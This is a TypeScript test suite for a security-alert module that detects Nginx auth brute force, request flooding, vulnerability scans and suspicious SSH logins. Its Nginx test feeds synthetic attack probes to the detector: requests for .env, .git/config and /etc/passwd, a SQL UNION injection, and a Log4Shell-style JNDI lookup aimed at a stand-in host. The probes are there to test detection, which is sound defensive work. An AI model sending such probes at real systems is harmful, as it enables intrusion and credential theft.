import assert from 'node:assert/strict';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';

import {
  DEFAULT_ALERT_CONFIG,
  applyPanelAlertConfigPatch,
  mergeAndValidateAlertConfig,
  normalizeStoredAlertConfig,
} from './alert-config.js';
import { resolveAlertMonitoringTarget } from './alert-metric-snapshot.js';
import {
  HOST_TCP_SYN_FLOOD_PROMQL,
  analyzeNginxSecurityAccessLog,
  analyzeSshAuthJournal,
  buildIpAllowlist,
  buildLlmTokenBurstObservation,
  collectHostNetworkEgressObservation,
  collectHostTcpSynFloodObservation,
  collectNginxSecurityObservations,
  collectSshSecurityObservations,
  isIpAllowed,
} from './security-alert-collectors.js';

function cloneConfig() {
  return JSON.parse(JSON.stringify(DEFAULT_ALERT_CONFIG));
}

function nginxTime(ms: number): string {
  const date = new Date(ms);
  const months = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  const dd = String(date.getUTCDate()).padStart(2, '0');
  const mon = months[date.getUTCMonth()];
  const yyyy = date.getUTCFullYear();
  const hh = String(date.getUTCHours()).padStart(2, '0');
  const mm = String(date.getUTCMinutes()).padStart(2, '0');
  const ss = String(date.getUTCSeconds()).padStart(2, '0');
  return `${dd}/${mon}/${yyyy}:${hh}:${mm}:${ss} +0000`;
}

function nginxLine(ip: string, ms: number, req: string, status: number): string {
  return `${ip} - - [${nginxTime(ms)}] "${req}" ${status} 128 "-" "curl/8.5"`;
}

test('IP/CIDR 白名单：支持 IPv4/IPv6、CIDR、IPv4 映射地址与回环默认放行', () => {
  const allow = buildIpAllowlist(['10.20.0.0/16', '203.0.113.5', '2001:db8::/32', 'bad-entry']);
  assert.equal(isIpAllowed('127.0.0.1', allow), true);
  assert.equal(isIpAllowed('::1', allow), true);
  assert.equal(isIpAllowed('10.20.4.9', allow), true);
  assert.equal(isIpAllowed('::ffff:10.20.4.9', allow), true);
  assert.equal(isIpAllowed('203.0.113.5', allow), true);
  assert.equal(isIpAllowed('2001:db8:abcd::1', allow), true);
  assert.equal(isIpAllowed('198.51.100.7', allow), false);
  assert.equal(isIpAllowed('198.51.100.7', allow, false), false);
  assert.equal(isIpAllowed('127.0.0.1', allow, false), false);
});

test('Nginx 安全分析：精准识别 401/403 鉴权爆破、CC 洪泛/429、敏感路径与注入扫描', () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const lines: string[] = [];

  // 窗口外噪音（15 分钟前），不应计入 5 分钟窗口
  for (let i = 0; i < 40; i += 1) {
    lines.push(nginxLine('198.51.100.1', now - 15 * 60_000, 'POST /api/ops/auth/login HTTP/1.1', 401));
  }

  // 鉴权爆破：35 次 401 + 5 次 403
  for (let i = 0; i < 35; i += 1) {
    lines.push(nginxLine('198.51.100.9', now - 60_000, 'POST /api/ops/auth/login HTTP/1.1', 401));
  }
  for (let i = 0; i < 5; i += 1) {
    lines.push(nginxLine('198.51.100.10', now - 30_000, 'GET /dobs/api/ops/observability/config HTTP/1.1', 403));
  }

  // 被动客户端轮询 401/403 与白名单来源、上游 LLM 网关 429 应被排除，不制造误报
  for (let i = 0; i < 60; i += 1) {
    lines.push(nginxLine('198.51.100.12', now - 25_000, 'POST /rdkstudio/api/telemetry/client-errors HTTP/1.1', 401));
    lines.push(nginxLine('198.51.100.13', now - 25_000, 'GET /rdkstudio/api/expert-center/catalog HTTP/1.1', 401));
    lines.push(nginxLine('10.10.1.9', now - 25_000, 'POST /api/ops/auth/login HTTP/1.1', 401));
    lines.push(nginxLine('198.51.100.14', now - 25_000, 'POST /rdkstudio/gateway/v1/chat/completions HTTP/1.1', 429));
  }

  // 静态资源与白名单/回环流量不计入 CC 单 IP 峰值
  for (let i = 0; i < 400; i += 1) {
    lines.push(nginxLine('203.0.113.10', now - 30_000, 'GET /assets/app.bundle.js HTTP/2.0', 200));
    lines.push(nginxLine('10.10.1.5', now - 30_000, 'GET /api/health HTTP/1.1', 200));
    lines.push(nginxLine('127.0.0.1', now - 30_000, 'GET /api/health HTTP/1.1', 200));
  }

  // 轻量本地桥心跳轮询不计入 CC 单 IP 洪泛峰值
  for (let i = 0; i < 450; i += 1) {
    lines.push(nginxLine('198.51.100.78', now - 20_000, 'GET /rdkstudio/api/local-bridge/status HTTP/1.1', 200));
  }

  // 外部攻击 IP 发起 CC + 触发 429
  for (let i = 0; i < 620; i += 1) {
    lines.push(nginxLine('198.51.100.77', now - 20_000, 'GET /api/devices/list?page=1 HTTP/1.1', i < 25 ? 429 : 200));
  }

  // 漏洞扫描与注入探针（带查询参数，验证既能检出又不把原始查询串透出到路径字段）
  const scanTargets = [
    'GET /.env HTTP/1.1',
    'GET /.git/config HTTP/1.1',
    'GET /wp-login.php HTTP/1.1',
    'GET /../../etc/passwd HTTP/1.1',
    'GET /api/search?q=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1',
    'GET /api/ping?x=${jndi:ldap://evil.invalid/a} HTTP/1.1',
  ];
  for (let i = 0; i < 18; i += 1) {
    lines.push(nginxLine('198.51.100.88', now - 10_000, scanTargets[i % scanTargets.length]!, 404));
  }

  const analysis = analyzeNginxSecurityAccessLog(lines.join('\n'), {
    nowMs: now,
    authWindowMinutes: 5,
    ccWindowMinutes: 5,
    vulnWindowMinutes: 5,
    trustedIps: ['10.10.0.0/16'],
  });

  assert.equal(analysis.authAbuse.total, 40);
  assert.equal(analysis.authAbuse.status401, 35);
  assert.equal(analysis.authAbuse.status403, 5);
  assert.equal(analysis.authAbuse.topIp?.key, '198.51.100.9');
  assert.equal(analysis.authAbuse.topPath?.key, '/api/ops/auth/login');

  assert.equal(analysis.ccOrRateLimit.rateLimited429, 25);
  assert.equal(analysis.ccOrRateLimit.topIp?.key, '198.51.100.77');
  assert.equal(analysis.ccOrRateLimit.topIp?.count, 620);

  assert.equal(analysis.vulnScan.total, 18);
  assert.equal(analysis.vulnScan.topIp?.key, '198.51.100.88');
  assert.ok(!analysis.vulnScan.topPath?.key.includes('UNION'));
});

test('collectNginxSecurityObservations：单次读盘输出三条观察，文件不可读时优雅降级 unknown', async () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const config = cloneConfig();
  let reads = 0;
  const log = [
    ...Array.from({ length: 205 }, () =>
      nginxLine('198.51.100.5', now - 30_000, 'POST /api/login HTTP/1.1', 401),
    ),
    ...Array.from({ length: 22 }, () =>
      nginxLine('198.51.100.6', now - 30_000, 'GET /api/chat HTTP/1.1', 429),
    ),
    ...Array.from({ length: 20 }, () =>
      nginxLine('198.51.100.7', now - 30_000, 'GET /.env HTTP/1.1', 404),
    ),
  ].join('\n');

  const observations = await collectNginxSecurityObservations(config, {
    nowMs: now,
    readAccessLogTail: async () => {
      reads += 1;
      return log;
    },
  });
  assert.equal(reads, 1, '三条 Nginx 安全规则应共享一次读盘');
  const byKey = new Map(observations.map((obs) => [obs.key, obs]));
  assert.equal(byKey.get('nginx-auth-abuse')?.unhealthy, true);
  assert.equal(byKey.get('nginx-auth-abuse')?.severity, 'critical');
  assert.equal(byKey.get('nginx-cc-or-rate-limit')?.unhealthy, true);
  assert.equal(byKey.get('nginx-cc-or-rate-limit')?.severity, 'warning');
  assert.equal(byKey.get('nginx-vuln-scan')?.unhealthy, true);
  assert.equal(byKey.get('nginx-vuln-scan')?.severity, 'warning');

  const unreadable = await collectNginxSecurityObservations(config, {
    readAccessLogTail: async () => {
      throw new Error('ENOENT: no such file');
    },
  });
  for (const obs of unreadable) {
    assert.equal(obs.unknown, true);
    assert.equal(obs.unhealthy, false);
  }
});

test('SSH 安全分析：暴力破解去重配对日志 + 非白名单登录告警 + 白名单放行', () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const recentTs = '2026-11-30T11:58:10+0000';
  const oldTs = '2026-11-30T11:20:00+0000';
  const lines = [
    // 窗口外（40m 前）不计入
    `${oldTs} prod sshd[10]: Accepted publickey for root from 198.51.100.99 port 2222 ssh2`,
    // 配对的 Invalid user + Failed password for invalid user 只计 1 次
    `${recentTs} prod sshd[11]: Invalid user oracle from 198.51.100.20 port 51001`,
    `${recentTs} prod sshd[11]: Failed password for invalid user oracle from 198.51.100.20 port 51001 ssh2`,
    // 针对 root 的密码爆破 2 次 + key 失败 1 次 + 认证中断 1 次
    `${recentTs} prod sshd[12]: Failed password for root from 198.51.100.20 port 51002 ssh2`,
    `${recentTs} prod sshd[13]: Failed password for root from 198.51.100.20 port 51003 ssh2`,
    `${recentTs} prod sshd[14]: Failed publickey for root from 198.51.100.21 port 51004 ssh2`,
    `${recentTs} prod sshd[15]: Connection closed by authenticating user admin 198.51.100.20 port 51005 [preauth]`,
    // 白名单 CIDR 内正常登录与失败重试 -> 豁免不触发暴力破解/非白名单登录
    `${recentTs} prod sshd[16]: Accepted publickey for root from 10.50.1.8 port 48000 ssh2`,
    `${recentTs} prod sshd[18]: Invalid user codex-egress from 10.50.1.8 port 48001`,
    `${recentTs} prod sshd[18]: Failed publickey for invalid user codex-egress from 10.50.1.8 port 48001 ssh2`,
    // 非白名单登录 -> 高危捕获
    `${recentTs} prod sshd[17]: Accepted password for root from 203.0.113.66 port 49000 ssh2`,
  ];

  const analysis = analyzeSshAuthJournal(lines.join('\n'), {
    nowMs: now,
    bruteforceWindowMinutes: 10,
    loginWindowMinutes: 10,
    trustedIps: ['10.50.0.0/16'],
  });

  assert.equal(analysis.bruteforce.total, 5, '配对 Invalid user + Failed password 不应重复双算');
  assert.equal(analysis.bruteforce.trustedFailedCount, 1, '白名单来源失败应计入豁免计数而非外部爆破');
  assert.equal(analysis.bruteforce.uniqueIps, 2);
  assert.equal(analysis.bruteforce.topIp?.key, '198.51.100.20');
  assert.equal(analysis.bruteforce.topUser?.key, 'root');
  assert.equal(analysis.unexpectedLogins.trustedCount, 1);
  assert.equal(analysis.unexpectedLogins.total, 1);
  assert.deepEqual(analysis.unexpectedLogins.records[0], {
    method: 'password',
    user: 'root',
    ip: '203.0.113.66',
  });
});

test('collectSshSecurityObservations：非白名单登录触发 critical，且未配白名单时提示配置方式', async () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const config = cloneConfig();
  const journal = [
    ...Array.from(
      { length: 35 },
      (_, idx) =>
        `2026-11-30T11:57:00+0000 prod sshd[${100 + idx}]: Failed password for root from 198.51.100.44 port ${40000 + idx} ssh2`,
    ),
    '2026-11-30T11:59:00+0000 prod sshd[200]: Accepted publickey for root from 203.0.113.77 port 51234 ssh2',
  ].join('\n');

  const observations = await collectSshSecurityObservations(config, {
    nowMs: now,
    readSshJournal: async () => journal,
  });
  const byKey = new Map(observations.map((obs) => [obs.key, obs]));
  assert.equal(byKey.get('host-ssh-bruteforce')?.unhealthy, true);
  assert.equal(byKey.get('host-ssh-bruteforce')?.severity, 'warning');
  assert.match(byKey.get('host-ssh-bruteforce')?.summary ?? '', /198\.51\.100\.44/);

  assert.equal(byKey.get('host-ssh-unexpected-login')?.unhealthy, true);
  assert.equal(byKey.get('host-ssh-unexpected-login')?.severity, 'critical');
  assert.match(byKey.get('host-ssh-unexpected-login')?.summary ?? '', /203\.0\.113\.77/);
  assert.match(byKey.get('host-ssh-unexpected-login')?.summary ?? '', /未配置 SSH 白名单/);

  // 配上白名单后同一登录不再报警
  config.security.sshTrustedIps = ['203.0.113.0/24'];
  const trustedObs = await collectSshSecurityObservations(config, {
    nowMs: now,
    readSshJournal: async () => journal,
  });
  const loginAfter = trustedObs.find((obs) => obs.key === 'host-ssh-unexpected-login');
  assert.equal(loginAfter?.unhealthy, false);
  assert.match(loginAfter?.summary ?? '', /白名单内正常登录 1 次/);
});

test('主机网络层 Prometheus 安全采集器：TCP 队列溢出、异常出站带宽与无数据时优雅降级', async () => {
  assert.ok(
    !HOST_TCP_SYN_FLOOD_PROMQL.includes('__name__=~'),
    'increase({__name__=~...}) 会导致 Prometheus 422 重复 labelset 错误，必须拆开求 increase 后相加',
  );
  const config = cloneConfig();

  const tcpWarn = await collectHostTcpSynFloodObservation(config, async () => 28);
  assert.equal(tcpWarn.unhealthy, true);
  assert.equal(tcpWarn.severity, 'warning');

  const tcpCrit = await collectHostTcpSynFloodObservation(config, async () => 150);
  assert.equal(tcpCrit.unhealthy, true);
  assert.equal(tcpCrit.severity, 'critical');

  const tcpMissing = await collectHostTcpSynFloodObservation(config, async () => null);
  assert.equal(tcpMissing.unhealthy, false);
  assert.equal(tcpMissing.unknown, true);

  const egressCrit = await collectHostNetworkEgressObservation(config, async () => 45.67);
  assert.equal(egressCrit.unhealthy, true);
  assert.equal(egressCrit.severity, 'critical');
  assert.match(egressCrit.summary, /45\.67 MB\/s/);

  const egressHealthy = await collectHostNetworkEgressObservation(config, async () => 3.2);
  assert.equal(egressHealthy.unhealthy, false);

  const egressMissing = await collectHostNetworkEgressObservation(config, async () => null);
  assert.equal(egressMissing.unhealthy, false);
  assert.equal(egressMissing.unknown, true);
});

test('SSH 安全分析：覆盖 keyboard-interactive/none 认证方式并标注高危', async () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const config = cloneConfig();
  const journal = [
    '2026-11-30T11:58:00+0000 prod sshd[301]: Accepted keyboard-interactive for ops from 198.51.100.55 port 41000 ssh2',
    '2026-11-30T11:59:00+0000 prod sshd[302]: Accepted none for guest from 198.51.100.56 port 41001 ssh2',
  ].join('\n');
  const observations = await collectSshSecurityObservations(config, {
    nowMs: now,
    readSshJournal: async () => journal,
  });
  const login = observations.find((obs) => obs.key === 'host-ssh-unexpected-login');
  assert.equal(login?.unhealthy, true);
  assert.equal(login?.severity, 'critical');
  assert.match(login?.summary ?? '', /ops@198\.51\.100\.55（keyboard-interactive·高危）/);
  assert.match(login?.summary ?? '', /guest@198\.51\.100\.56（none·高危）/);
});

test('LLM 短窗异常盗刷预警：定位高耗账号及占比，区分正常高峰、预警与严重阈值', () => {
  const config = cloneConfig();
  const normalPeak = buildLlmTokenBurstObservation(config, {
    token_total: 20_654_528,
    run_count: 3,
    top_account_id: 'heavy_dev',
    top_account_tokens: 18_892_825,
    top_account_runs: 1,
  });
  assert.equal(normalPeak.unhealthy, false);

  const warn = buildLlmTokenBurstObservation(config, {
    token_total: 42_000_000,
    run_count: 85,
    top_account_id: 'attacker_42',
    top_account_tokens: 37_800_000,
    top_account_runs: 78,
  });
  assert.equal(warn.unhealthy, true);
  assert.equal(warn.severity, 'warning');
  assert.match(warn.summary, /attacker_42 占 90%/);

  const crit = buildLlmTokenBurstObservation(config, {
    token_total: 90_000_000,
    run_count: 240,
    top_account_id: '',
    top_account_tokens: 81_000_000,
    top_account_runs: 220,
  });
  assert.equal(crit.unhealthy, true);
  assert.equal(crit.severity, 'critical');
  assert.match(crit.summary, /匿名账号 占 90%/);
});

test('告警配置兼容与最小落盘：旧配置文件缺 security 字段正常加载，非法 IP 被 schema 拦截', async () => {
  const legacyNormalized = normalizeStoredAlertConfig({
    version: 1,
    updatedAt: null,
    global: { enabled: true },
    notification: {},
    synthetic: {},
    logSignatures: {},
    rules: {},
  });
  assert.deepEqual(legacyNormalized.security, { sshTrustedIps: [], nginxTrustedIps: [] });
  assert.equal(legacyNormalized.rules['host-ssh-unexpected-login'].enabled, true);

  assert.throws(() =>
    mergeAndValidateAlertConfig(legacyNormalized, {
      security: { sshTrustedIps: ['not-an-ip!!'] },
    }),
  );

  // 最小 diff 落盘测试：只改 security.sshTrustedIps 不应物化默认规则
  const dir = await mkdtemp(path.join(os.tmpdir(), 'dobs-sec-cfg-'));
  const file = path.join(dir, 'config.json');
  const prevPath = process.env.RDK_ALERT_CONFIG_PATH;
  process.env.RDK_ALERT_CONFIG_PATH = file;
  try {
    await writeFile(
      file,
      `${JSON.stringify(
        {
          version: 1,
          updatedAt: '2026-10-01T00:00:00.000Z',
          global: { enabled: true },
          rules: { 'disk-space': { enabled: true, threshold: 90, criticalThreshold: 95 } },
        },
        null,
        2,
      )}\n`,
      'utf8',
    );
    const result = await applyPanelAlertConfigPatch({
      security: { sshTrustedIps: ['10.20.0.0/16'] },
    });
    assert.equal(result.changed, true);
    assert.deepEqual(result.plan.changedFields, ['security.sshTrustedIps']);
    assert.deepEqual(result.plan.changedRuleKeys, []);
    const onDisk = JSON.parse(await readFile(file, 'utf8'));
    assert.deepEqual(onDisk.security, { sshTrustedIps: ['10.20.0.0/16'] });
    assert.deepEqual(Object.keys(onDisk.rules), ['disk-space']);
  } finally {
    if (prevPath === undefined) delete process.env.RDK_ALERT_CONFIG_PATH;
    else process.env.RDK_ALERT_CONFIG_PATH = prevPath;
    await rm(dir, { recursive: true, force: true });
  }
});

test('新安全规则的实时看板深链路由准确指向 PromQL / 日志 / 运营指标', () => {
  assert.match(resolveAlertMonitoringTarget({ alertKey: 'host-tcp-syn-flood' })?.hash ?? '', /^signals\/promql\?/);
  assert.match(resolveAlertMonitoringTarget({ alertKey: 'host-network-egress-spike' })?.hash ?? '', /^signals\/promql\?/);
  assert.match(resolveAlertMonitoringTarget({ alertKey: 'nginx-auth-abuse' })?.hash ?? '', /^signals\/logs\?.*service=rdstudio-access/);
  assert.match(resolveAlertMonitoringTarget({ alertKey: 'host-ssh-unexpected-login' })?.hash ?? '', /^signals\/logs\?/);
  assert.equal(resolveAlertMonitoringTarget({ alertKey: 'llm-token-burst' })?.hash, 'operator-metrics');
});

test('Nginx CC：服务端 5xx 引发的客户端重试不计入单 IP 峰值，摘要注明剔除数量', async () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const config = cloneConfig();
  const log = [
    // 接口故障：客户端按固定频率重试上报，全部被服务端 503 拒绝
    ...Array.from({ length: 602 }, () =>
      nginxLine('198.51.100.170', now - 30_000, 'POST /rdkstudio/api/telemetry/run HTTP/1.1', 503),
    ),
    ...Array.from({ length: 300 }, () =>
      nginxLine('198.51.100.171', now - 30_000, 'POST /rdkstudio/api/telemetry/run HTTP/1.1', 502),
    ),
    // 5xx 与正常响应混合：原始总数 690 超过阈值，但只有 100 次被真正处理
    ...Array.from({ length: 590 }, () =>
      nginxLine('198.51.100.174', now - 30_000, 'POST /rdkstudio/api/telemetry/run HTTP/1.1', 503),
    ),
    ...Array.from({ length: 100 }, () =>
      nginxLine('198.51.100.174', now - 30_000, 'GET /rdkstudio/api/credits/my-status HTTP/1.1', 200),
    ),
  ].join('\n');

  const analysis = analyzeNginxSecurityAccessLog(log, {
    nowMs: now,
    authWindowMinutes: 5,
    ccWindowMinutes: 5,
    vulnWindowMinutes: 5,
  });
  assert.equal(analysis.ccOrRateLimit.totalNonStatic, 1592);
  assert.equal(analysis.ccOrRateLimit.topIp?.key, '198.51.100.174');
  assert.equal(analysis.ccOrRateLimit.topIp?.count, 100);
  assert.equal(analysis.ccOrRateLimit.serverError5xx, 1492);
  assert.equal(analysis.ccOrRateLimit.top5xxIp?.key, '198.51.100.170');
  assert.equal(analysis.ccOrRateLimit.top5xxIp?.count, 602);

  const observations = await collectNginxSecurityObservations(config, {
    nowMs: now,
    readAccessLogTail: async () => log,
  });
  const cc = observations.find((obs) => obs.key === 'nginx-cc-or-rate-limit');
  assert.equal(cc?.unhealthy, false);
  assert.equal(cc?.severity, 'warning');
  assert.match(cc?.summary ?? '', /单 IP 峰值 100 次（来源 198\.51\.100\.174/);
  assert.match(cc?.summary ?? '', /已剔除服务端 5xx 响应 1492 次/);
  assert.match(cc?.summary ?? '', /198\.51\.100\.170 602 次/);
  assert.match(cc?.summary ?? '', /不计入 CC 峰值，由 Nginx 5xx 规则覆盖/);
});

test('Nginx CC：全部为服务端 5xx 时不报外部高频 IP；单 IP 5xx 达严重阈值仍告警', async () => {
  const now = Date.UTC(2026, 10, 30, 12, 0, 0);
  const config = cloneConfig();
  const critical = Number(config.rules['nginx-cc-or-rate-limit'].criticalThreshold);
  const belowCritical = Array.from({ length: critical - 1 }, () =>
    nginxLine('198.51.100.175', now - 30_000, 'POST /api/expensive HTTP/1.1', 503),
  ).join('\n');
  const atCritical = Array.from({ length: critical }, () =>
    nginxLine('198.51.100.175', now - 30_000, 'POST /api/expensive HTTP/1.1', 503),
  ).join('\n');

  const quiet = await collectNginxSecurityObservations(config, {
    nowMs: now,
    readAccessLogTail: async () => belowCritical,
  });
  const quietCc = quiet.find((obs) => obs.key === 'nginx-cc-or-rate-limit');
  assert.equal(quietCc?.unhealthy, false);
  assert.match(quietCc?.summary ?? '', /无服务端 5xx 之外的外部高频 IP/);

  const loud = await collectNginxSecurityObservations(config, {
    nowMs: now,
    readAccessLogTail: async () => atCritical,
  });
  const loudCc = loud.find((obs) => obs.key === 'nginx-cc-or-rate-limit');
  assert.equal(loudCc?.unhealthy, true);
  assert.equal(loudCc?.severity, 'critical');
  assert.match(loudCc?.summary ?? '', /已达单 IP 严重阈值，需判别是否为攻击导致过载/);
});
